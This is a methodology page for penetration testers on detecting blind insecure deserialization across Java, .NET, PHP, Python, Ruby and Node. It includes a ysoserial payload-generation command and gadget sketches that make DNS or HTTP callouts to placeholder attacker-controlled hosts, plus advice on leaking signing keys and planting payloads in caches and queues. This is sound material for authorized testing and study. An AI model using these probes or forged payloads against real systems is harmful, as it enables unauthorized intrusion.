# Detection & Blind Exploitation

How to find deserialization when there's **no reflection and no error** — the common
case. Passive recognition, active OOB/time gadgets, error oracles, entropy heuristics,
and classpath gadget-probing. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha ·
`★` high-signal.

---

## Passive recognition (no requests)

**▸ Decode everything.** Run every cookie, hidden field, token, and interesting param
through: URL-decode → base64/base64url → gzip/zlib → hex. Automate with a small script or
Burp's Inspector / `base64 -d | xxd | head`. A string that decodes to structured bytes is
a candidate.

**▸ Signature match (the fast tell):**
```
rO0AB…            → Java native (AC ED 00 05)
AAEAAAD/////      → .NET BinaryFormatter
gASV / gAWV / gAN → Python pickle (proto 4 / 5 / 2-3)
BAh…              → Ruby Marshal (\x04\x08)
Tzo… / YTo…       → PHP serialize (O: / a:)  [also raw O:… a:…]
/wEP… (+ __VIEWSTATEGENERATOR) → ASP.NET ViewState
H4sI…             → gzip wrapper (decode again)
{"$type"/"@type"/"py/object"/"_$$ND_FUNC$$_" → polymorphic/Node
```
(Full table in `01-concepts-and-detection.md`.)

**▸ Entropy / length heuristic.** Native blobs are medium-entropy, often base64 with
visible structure; truly high uniform entropy = encrypted (likely signed/AES — note it,
you may still forge if the key leaks). Very long cookies/fields are suspicious.

**▸ White-box inventory.** If you have source/config: grep for the sinks —
`unserialize(`, `readObject(`, `ObjectInputStream`, `BinaryFormatter`, `LosFormatter`,
`TypeNameHandling`, `enableDefaultTyping`, `yaml.load`/`unsafe_load`, `pickle.loads`,
`Marshal.load`, `YAML.load`, `node-serialize`, `fromXML`, `Hessian`. Then read
`composer.json`/`pom.xml`/`*.csproj`/`requirements.txt`/`Gemfile`/`package.json` to know
which gadget libraries exist.

---

## Active confirmation

**▸ Corruption probe.** Send a valid value and a byte-corrupted copy. Divergence (type
error, `500`, class-not-found, `__PHP_Incomplete_Class`, `StreamCorruptedException`,
ViewState MAC error) confirms deserialization and often fingerprints the stack.

**▸ Harmless-object / type-swap probe.** Inject a known-safe object or swap the native
type (PHP `b:1;`, Java `String`, pickle int). No error where garbage errors = arbitrary
types are accepted.

**▸ Error-message oracle.** Deliberately trigger a type mismatch to leak class names,
library versions, and file paths in the stack trace — this tells you which gadget family
to try and whether a filter is present.

---

## Blind / OOB gadgets (zero-impact execution proof) ★

Use these **before** any RCE on a client box: they prove the sink deserializes attacker
data without running a command.

**▸ Java `URLDNS` ★** — JRE-only, no library, no RCE; a DNS hit = deserialization.
```bash
java -jar ysoserial.jar URLDNS 'http://‹ID›.‹collab›.oast.site/' | base64 -w0
```

**▸ Java `JRMPClient` reach probe.** If `URLDNS` is filtered, a `JRMPClient` to your
listener confirms outbound RMI from the sink.

**▸ PHP `phar://` file-stat probe.** Point a file op at a `phar://` you host/upload; the
gadget's `__wakeup`/`__destruct` can do a benign DNS/HTTP callout instead of `system`.

**▸ Python pickle DNS probe.** `__reduce__` → `socket.gethostbyname('‹ID›.oast.site')`
(or `urllib.request.urlopen`). Confirms `pickle.loads` with no shell command.

**▸ .NET callback gadget.** A gadget whose chain resolves/loads a URL (or
`ObjectDataProvider`→`WebClient.DownloadString('http://‹ID›.oast.site')`) confirms
ViewState/BinaryFormatter execution; needed because ViewState RCE often returns a generic
`500` regardless of success.

**▸ Ruby/Node callback.** A Ruby gadget `to_s`/dispatch that does an HTTP GET, or a
`node-serialize` IIFE doing `dns.lookup('‹ID›.oast.site')` — DNS/HTTP proof without RCE.

**▸ Time-delay fallback.** When DNS/HTTP egress is blocked, use a sleeping command/gadget
and compare latency (TRUE: slow, FALSE: fast). Last-resort confirmation on air-gapped
sinks.

> Set up callback infra (Burp **Collaborator**, **interactsh**, or your own logging host)
> and use a **unique subdomain per injection point** so a hit tells you exactly which
> cookie/field/header is vulnerable.

---

## Gadget-probing the classpath (black-box Java) ★

You often don't know which libraries are present. **GadgetProbe** (Burp extension /
standalone) serializes individual class-name probes and watches DNS: if a class resolves,
the sink's deserializer touches it, revealing the library.

```
GadgetProbe → wordlist of class names → each triggers a DNS lookup iff present
            → map present libraries → choose matching ysoserial family
```
Workflow: run the common-libraries wordlist → see which of `commons-collections`,
`spring`, `groovy`, `rome`, etc. resolve → pick `CommonsCollections1` vs `Spring1` vs
`Groovy1` accordingly. Pair with **Freddy** (Burp) which auto-detects and can test many
Java/.NET serializers.

---

## Second-order / stored deserialization ★

The inject point and the dangerous `load` are different code paths and often different
times:
1. Store a serialized blob in a field that is **persisted** (profile, note, filename,
   cache key, queue message, DB column).
2. The blob is deserialized later by a **report generator, admin console, cron job,
   cache read, or worker** — frequently in a higher-privilege context.
3. Plant a **unique OOB marker per field** and wait; a delayed callback reveals both the
   vulnerable field and the (often internal/admin) consumer.

⚑ Caches (Redis/Memcached) and message queues are the highest-value stored sinks —
writing a cache value or a queue message you don't "see" deserialized is classic blind
deserialization.

---

## Distinguishing signed/encrypted blobs

- **Signed (HMAC/MAC):** forging needs the key. Note the format, then pivot to leaking the
  key (config disclosure, LFI, default keys, source leak). ViewState MAC, Laravel
  `APP_KEY` cookies, Rails `secret_key_base`, JWT signing keys.
- **Encrypted:** you can't read/forge without the key, but the same key-leak pivots apply;
  a decryption oracle or padding-oracle (separate bug class) can also unlock it.
- **Unsigned:** forge immediately — this is the easy win; always check signing first.

## Key references

- [PortSwigger — Identifying insecure deserialization](https://portswigger.net/web-security/deserialization#how-to-identify-insecure-deserialization)
- [BishopFox — GadgetProbe](https://bishopfox.com/blog/gadgetprobe)
- [NCC Group — Freddy (Burp extension)](https://github.com/nccgroup/freddy)
